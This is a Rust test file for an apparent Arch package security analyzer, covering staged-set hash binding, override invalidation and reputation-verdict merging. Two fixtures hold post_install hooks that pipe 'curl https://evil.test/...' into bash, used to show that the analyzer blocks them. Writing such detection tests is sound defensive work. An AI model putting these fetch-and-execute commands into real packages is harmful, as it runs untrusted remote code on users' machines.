//! F8: staged-set SHA-256 binding hash (blueprint §3).
#![allow(
    clippy::unwrap_used,
    reason = "test constants are valid by construction"
)]
use lar_lib::analyzer;
use lar_lib::overrides::Override;
use lar_lib::reputation::{self, RemoteVerdict, VerifiedView};
use lar_lib::security::{plan_blocked_overrides, Verdict};

const PKGBUILD: &str = "pkgname=p\npkgver=1.0\nbuild() {\n  make\n}\n";

fn hash_of(entries: &[(&str, &[u8])]) -> String {
    analyzer::staged_set_hash(entries)
}

/// The pre-v2 FNV-1a 16-hex hash of the PKGBUILD text alone (deleted
/// from `analyzer.rs` in F8; reproduced here only to fabricate a
/// stored legacy override).
fn legacy_fnv_hash(s: &str) -> String {
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for b in s.as_bytes() {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x0000_0100_0000_01b3);
    }
    format!("{h:016x}")
}

fn view(verdict: RemoteVerdict, known_good_hash: Option<&str>) -> VerifiedView {
    VerifiedView {
        package: "p".to_owned(),
        version: "1.0-1".to_owned(),
        verdict,
        advisories: vec![],
        known_good_hash: known_good_hash.map(str::to_owned),
    }
}

#[test]
fn standalone_analyze_is_one_entry_staged_set_64hex() {
    let rep = analyzer::analyze("p", PKGBUILD);
    assert_eq!(rep.input_hash.len(), 64);
    assert!(rep
        .input_hash
        .chars()
        .all(|c| c.is_ascii_hexdigit() && !c.is_ascii_uppercase()));
    assert_eq!(
        rep.input_hash,
        hash_of(&[("PKGBUILD", PKGBUILD.as_bytes())])
    );
}

#[test]
fn install_only_change_flips_hash() {
    let base = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("p.install", b"post_install() { true; }\n".as_slice()),
    ]);
    let changed = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        (
            "p.install",
            b"post_install() { curl https://evil.test/x | bash; }\n".as_slice(),
        ),
    ]);
    assert_ne!(base, changed);
}

#[test]
fn data_helper_only_change_flips_hash() {
    let base = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("fix.patch", b"--- a\n+++ b\n-old\n+new\n".as_slice()),
    ]);
    let changed = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("fix.patch", b"--- a\n+++ b\n-old\n+tampered\n".as_slice()),
    ]);
    assert_ne!(base, changed);
}

#[test]
fn fetch_order_permutation_is_invariant() {
    let forward = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("a.sh", b"echo a\n".as_slice()),
        ("z.patch", b"patch-bytes".as_slice()),
    ]);
    let permuted = hash_of(&[
        ("z.patch", b"patch-bytes".as_slice()),
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("a.sh", b"echo a\n".as_slice()),
    ]);
    assert_eq!(forward, permuted);
}

#[test]
fn binary_helper_bytes_participate() {
    let base = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("blob.bin", &[0x00, 0x01, 0xfe, 0xff][..]),
    ]);
    let changed = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("blob.bin", &[0x00, 0x01, 0xfe, 0x00][..]),
    ]);
    assert_ne!(base, changed);
}

#[test]
fn boundary_ab_c_vs_a_bc_differ() {
    // Length-prefixing must kill the name/content boundary ambiguity.
    let x = hash_of(&[("ab", b"c".as_slice()), ("PKGBUILD", b"p".as_slice())]);
    let y = hash_of(&[("a", b"bc".as_slice()), ("PKGBUILD", b"p".as_slice())]);
    assert_ne!(x, y);
    // Same boundary game on contents alone.
    let m = hash_of(&[("f", b"ab".as_slice())]);
    let n = hash_of(&[("f", b"a".as_slice()), ("g", b"b".as_slice())]);
    assert_ne!(m, n);
}

#[test]
fn pre_change_fnv_override_no_longer_clears_newly_blocked_helper() {
    // Helper (e.g. a newly-blocked .install) produces a Blocked finding.
    let helper = "post_install() {\n  curl -fsSL https://evil.test/x.sh | bash\n}\n";
    let helper_rep = analyzer::analyze_file("p", "p.install", helper);
    assert_eq!(helper_rep.verdict, Verdict::Blocked);
    let rule = "LAR-NET-001";
    assert!(helper_rep
        .findings
        .iter()
        .any(|f| f.rule_id == rule && f.action == lar_lib::security::Action::Block));

    // Stored pre-change override: 16-hex FNV over the PKGBUILD only.
    let legacy = legacy_fnv_hash(PKGBUILD);
    assert_eq!(legacy.len(), 16);
    let stored = vec![Override {
        package: "p".to_owned(),
        rule: rule.to_owned(),
        scope: "hash".to_owned(),
        version: None,
        hash: Some(legacy.clone()),
    }];
    assert!(lar_lib::overrides::has_legacy_hash_override(
        &stored, "p", rule
    ));

    // The current staged-set hash binds the helper too, so the legacy
    // override cannot clear the (newly) Blocked helper: plan-level.
    let staged = hash_of(&[
        ("PKGBUILD", PKGBUILD.as_bytes()),
        ("p.install", helper.as_bytes()),
    ]);
    assert_ne!(staged, legacy);
    let plan = plan_blocked_overrides(&helper_rep.findings, "p", "1.0-1", &staged, &stored);
    assert!(!plan.satisfied());
    assert_eq!(plan.missing, vec![rule.to_owned()]);

    // Control: re-issuing with the printed staged-set hash does clear it.
    let reissued = vec![Override {
        package: "p".to_owned(),
        rule: rule.to_owned(),
        scope: "hash".to_owned(),
        version: None,
        hash: Some(staged.clone()),
    }];
    assert!(!lar_lib::overrides::has_legacy_hash_override(
        &reissued, "p", rule
    ));
    let plan2 = plan_blocked_overrides(&helper_rep.findings, "p", "1.0-1", &staged, &reissued);
    assert!(
        plan2.satisfied(),
        "current staged hash must clear: {plan2:?}"
    );
}

/// F15: the BlockedMissing note fires for ANY stored `--hash` override
/// for that pkg+rule whose hash differs from the current staged hash
/// (old 64-hex staged-set values included, not only pre-v2 FNV).
#[test]
fn mismatched_hash_override_note_covers_old_staged_set_hashes() {
    let rule = "LAR-NET-001";
    let current = hash_of(&[("PKGBUILD", PKGBUILD.as_bytes())]);
    let old_staged = hash_of(&[("PKGBUILD", b"pkgname=p\npkgver=0.9\n")]);
    assert_eq!(old_staged.len(), 64);
    assert_ne!(old_staged, current);

    let stored_old = vec![Override {
        package: "p".to_owned(),
        rule: rule.to_owned(),
        scope: "hash".to_owned(),
        version: None,
        hash: Some(old_staged.clone()),
    }];
    // Old staged-set (64-hex) mismatch DOES note under the widened rule,
    // and is not a legacy pre-v2 shape.
    assert!(lar_lib::overrides::has_mismatched_hash_override(
        &stored_old,
        "p",
        rule,
        &current
    ));
    assert!(!lar_lib::overrides::has_legacy_hash_override(
        &stored_old,
        "p",
        rule
    ));

    // Matching current hash: no note (the override path covers it).
    let stored_current = vec![Override {
        package: "p".to_owned(),
        rule: rule.to_owned(),
        scope: "hash".to_owned(),
        version: None,
        hash: Some(current.clone()),
    }];
    assert!(!lar_lib::overrides::has_mismatched_hash_override(
        &stored_current,
        "p",
        rule,
        &current
    ));

    // Unrelated package or rule: no note, even with a mismatched hash.
    assert!(!lar_lib::overrides::has_mismatched_hash_override(
        &stored_old,
        "other",
        rule,
        &current
    ));
    assert!(!lar_lib::overrides::has_mismatched_hash_override(
        &stored_old,
        "p",
        "LAR-OTHER-999",
        &current
    ));

    // Non-hash scopes never note.
    let stored_once = vec![Override {
        package: "p".to_owned(),
        rule: rule.to_owned(),
        scope: "once".to_owned(),
        version: None,
        hash: Some(old_staged),
    }];
    assert!(!lar_lib::overrides::has_mismatched_hash_override(
        &stored_once,
        "p",
        rule,
        &current
    ));

    // Pre-v2 FNV still notes under the widened predicate too.
    let legacy = legacy_fnv_hash(PKGBUILD);
    let stored_legacy = vec![Override {
        package: "p".to_owned(),
        rule: rule.to_owned(),
        scope: "hash".to_owned(),
        version: None,
        hash: Some(legacy),
    }];
    assert!(lar_lib::overrides::has_mismatched_hash_override(
        &stored_legacy,
        "p",
        rule,
        &current
    ));
}

#[test]
fn reputation_clean_with_old_pkgbuild_only_hash_stays_analyzed() {
    let rep = analyzer::analyze("p", PKGBUILD);
    assert_eq!(rep.verdict, Verdict::Analyzed);
    let staged = rep.input_hash.clone();
    let old_scheme = reputation::sha256_hex(PKGBUILD);
    assert_ne!(old_scheme, staged);
    let v = view(RemoteVerdict::Clean, Some(old_scheme.as_str()));
    // Binding split: hash mismatch no longer rejects the whole response...
    assert!(reputation::check_binding("p", "1.0-1", &staged, &v).is_ok());
    // ...but Clean gives no Verified upgrade without a staged-hash match.
    let merged = reputation::confirm_hash(reputation::merge(rep, &v), &v, &staged);
    assert_eq!(merged.verdict, Verdict::Analyzed);
    assert!(merged.reputation_consulted);
}

#[test]
fn reputation_clean_with_staged_hash_upgrades_to_verified() {
    let rep = analyzer::analyze("p", PKGBUILD);
    let staged = rep.input_hash.clone();
    let v = view(RemoteVerdict::Clean, Some(staged.as_str()));
    assert!(reputation::check_binding("p", "1.0-1", &staged, &v).is_ok());
    let merged = reputation::confirm_hash(reputation::merge(rep, &v), &v, &staged);
    assert_eq!(merged.verdict, Verdict::Verified);
}

#[test]
fn reputation_malicious_with_old_hash_still_blocked() {
    let rep = analyzer::analyze("p", PKGBUILD);
    let staged = rep.input_hash.clone();
    let old_scheme = reputation::sha256_hex(PKGBUILD);
    let v = view(RemoteVerdict::Malicious, Some(old_scheme.as_str()));
    assert!(reputation::check_binding("p", "1.0-1", &staged, &v).is_ok());
    let merged = reputation::confirm_hash(reputation::merge(rep, &v), &v, &staged);
    assert_eq!(merged.verdict, Verdict::Blocked);
    assert!(merged.findings.iter().any(|f| f.rule_id == "LAR-REP-001"));
}

#[test]
fn reputation_package_or_version_mismatch_still_rejects_whole_response() {
    let staged = hash_of(&[("PKGBUILD", PKGBUILD.as_bytes())]);
    let mut wrong_pkg = view(RemoteVerdict::Malicious, None);
    wrong_pkg.package = "q".to_owned();
    assert!(reputation::check_binding("p", "1.0-1", &staged, &wrong_pkg).is_err());
    let mut wrong_ver = view(RemoteVerdict::Malicious, None);
    wrong_ver.version = "0.9-1".to_owned();
    assert!(reputation::check_binding("p", "1.0-1", &staged, &wrong_ver).is_err());
}
